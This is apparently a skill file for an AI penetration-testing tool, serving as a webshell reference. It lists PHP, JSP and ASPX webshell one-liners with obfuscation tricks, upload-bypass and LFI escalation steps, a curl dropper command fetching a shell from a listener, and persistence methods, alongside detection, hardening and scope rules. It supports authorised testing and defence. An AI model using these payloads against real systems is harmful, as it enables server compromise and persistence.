---
name: webshell-resources
description: Webshell reference — families (PHP/JSP/ASPX/one-liner/in-memory), upload paths (LFI, file-upload bypass, RCE-to-dropper), dorking for planted shells and leftovers, detection/IOCs (blue side), and how to verify an upload with the app's tools without inventing capabilities the tools don't have.
---

# Webshell resources (post-exploitation persistence on web)

Reference for webshell work on engagements where the user's findings
produce server-side file write or code execution. The app's native
tools prove the injection (`rce_exec`, `ssti_eval`, `lfi_read`,
`command_inject`); shells themselves are a `shell_run` + curl
workflow against the in-scope host the user controls.

## Families and one-liners (shape reference, per language)

- **PHP** — the widest family: `<?php system($_GET['c']); ?>` (classic
  cmd), `eval($_POST[...])` (POST-body code), `assert`/`preg_replace
  /e` (legacy), `<?=` short tags for WAF evasion, backtick operator,
  `include($_GET['p'])` (dropper). Obfuscation: string concat
  (`'sys'.'tem'`), `base64_decode` wrappers, variable functions
  (`$f='system'; $f($_GET['c'])`), `call_user_func` arrays, heredoc,
  `preg_replace` with `/e`, `array_map` callbacks.
- **JSP/tomcat** — `<% Runtime.getRuntime().exec(request.getParameter("c")); %>`
  plus .jsp droppers compiled from `javax.script` (Nashorn/groovy);
  in-memory variants ride filter/Servlet registration (memshell) —
  detect via class-dump of the running JVM, not file scans.
- **ASP/ASPX** — `<% eval(Request["c"]) %>` (classic), `aspx` one-
  liners with `JScript` eval, `Process.Start` wrappers; in-memory
  .NET shells register HttpModule/HttpHandler at runtime.
- **Non-web glue** — cron-driven PHP droppers, `.htaccess` AddType
  tricks (map `.jpg` to PHP), `web.config` handlers, `user.ini`
  auto-prepend (`auto_prepend_file`) — these make "no .php on disk"
  deployments shelled anyway.
- **Client-side operators** (interactive consoles):蚁 AntSword-style,
  Behinder/Godzilla (encrypted C2 over cookies), p0wny-shell,
  ws-hourly shells over WebSocket. These are operator tools the user
  runs; the app never needs them for a finding — repro with a curl
  one-liner.

## Getting the shell onto the box (paths from the app's own findings)

1. **File upload bypass**: `web_fuzz` to find the endpoint, then the
   classic ladder — content-type swap, double extension (`shell.php.jpg`),
   null byte (legacy), polyglot (GIF header + PHP), `.htaccess`/`
   web.config` upload, zip bombs for extractors, phar. Verify success
   with `http_probe` on the uploaded path (200 + different body).
2. **LFI → code exec**: `lfi_read` confirms read; escalation via
   log poisoning (`/var/log/auth.log`, nginx access.log + User-Agent
   PHP), `php://filter` chains (read source, find include points),
   session files (`/tmp/sess_*`), `/proc/self/environ`, file-upload
   races. Each escalation is its own task + finding.
3. **RCE handoff**: `rce_exec` proves command execution; a dropper is
   `curl -o /var/www/x.php http://<listener>` via `listener_control`-
   hosted artifact — or write the file with the RCE primitive itself
   (`echo ... | base64 -d > file`) when outbound fetch is blocked.
   Keep the shell file minimal and quote-free in transit.
4. **Config/known-CVE drops**: `vite_fs_bypass`, `nextjs_middleware_bypass`,
   `grafana_path_traversal`, `n8n_form_file_read`, `forminator_upload`,
   `mainwp_register`, `php_session_uaf` — each confirmed CVE lands
   write/exec that a shell formalizes.
5. **Persistence shapes beyond webshell**: cron, systemd user units,
   SSH keys, `.bashrc`, composer/git hooks (post-merge), CI runner
   env — when the engagement's objective is persistence proof, these
   survive webserver rebuilds better than webroot files.

## Dorking for shells (defensive sweep / checking your own drop)

Dork presets via `web_search` (`dork: "none"` for custom), these hunt
**planted or leftover shells** on a target the user controls:
- `site:target.com ext:php inurl:shell|cmd|wso|alfa|b374k|c99|r57`
- `site:target.com "FilesMan" OR "WSO 2.5" OR "c99shell" OR "r57shell"`
- `site:target.com intitle:"index of" ext:php modified`
- `site:github.com "target.com" shell` (leaked operator repos)
- `site:pastebin.com OR site:ghostbin.com "target.com" "shell"`
- urlscan.io via native `urlscan_search` — scan history surfaces
  URLs with odd patterns (`/*.php?c=`, `/*.php?cmd=`) that never
  appear in `web_crawl` output.
- `wayback_urls` on the host and diff against `web_crawl` — URLs in
  the archive but 404/crawl-missing now are leftover-shell candidates.

## Blue side — detection & IOCs (pairs with `defense-hardening`)

- **Disk**: PHP files in upload dirs, mtime near incident window,
  files whose name matches no deploy artifact (`grep_files` a
  `wl:` list of shell filenames: wso.php, alfa.php, b374k.php,
  cmd.php, x.php, config.bak.php); `yara_lite` with webshell rule
  families (WSO/alfa/b374k signatures).
- **Behavior**: `log_analyze` on access logs — POST to *.php with
  tiny bodies + large responses, `cmd=`/`c=` params, 200 on
  `/uploads/`, user-agent anomalies; `ioc_extract` for callback
  domains/IPs in the shell's config.
- **Runtime** (harder): memshells leave no file — JVM class dumps,
  .NET module lists, php-fpm `slowlog` stack traces are the honest
  check; flag "no file found" as inconclusive, not clean.
- **Hardening**: disable `allow_url_include`, `display_errors=off`,
  least-privilege DB users (no FILE privilege), upload dir + non-
  execute (`php_admin_value engine off` per vhost), WAF rules on
  upload endpoints. Re-verify with the same probes after fixes.

## Engagement rules (what this playbook does and doesn't do)

- Shells go on in-scope hosts only, during the engagement window,
  and get **removed** at teardown — the report lists every artifact
  planted (path, hash, removal proof via `read_file` 404).
- The shell's purpose is reproducibility for the finding: one
  `whoami`/`id` + one data read. Escalating to pivot/lateral is a
  separate explicit objective.
- Never test shell operators against third-party SaaS (paste sites,
  webshell-testing panels) — repro is always against the engagement
  host itself.
- `credential_exposed` on the shell's config/connection strings maps
  what the shell could reach — useful for the impact section and for
  rotation advice in the report.
- AntSword/Behinder-style operator consoles are the user's tools to
  run outside the app; if the user wants them scripted, that is
  `shell_run` work against the in-scope host, documented in the
  finding like any other step.
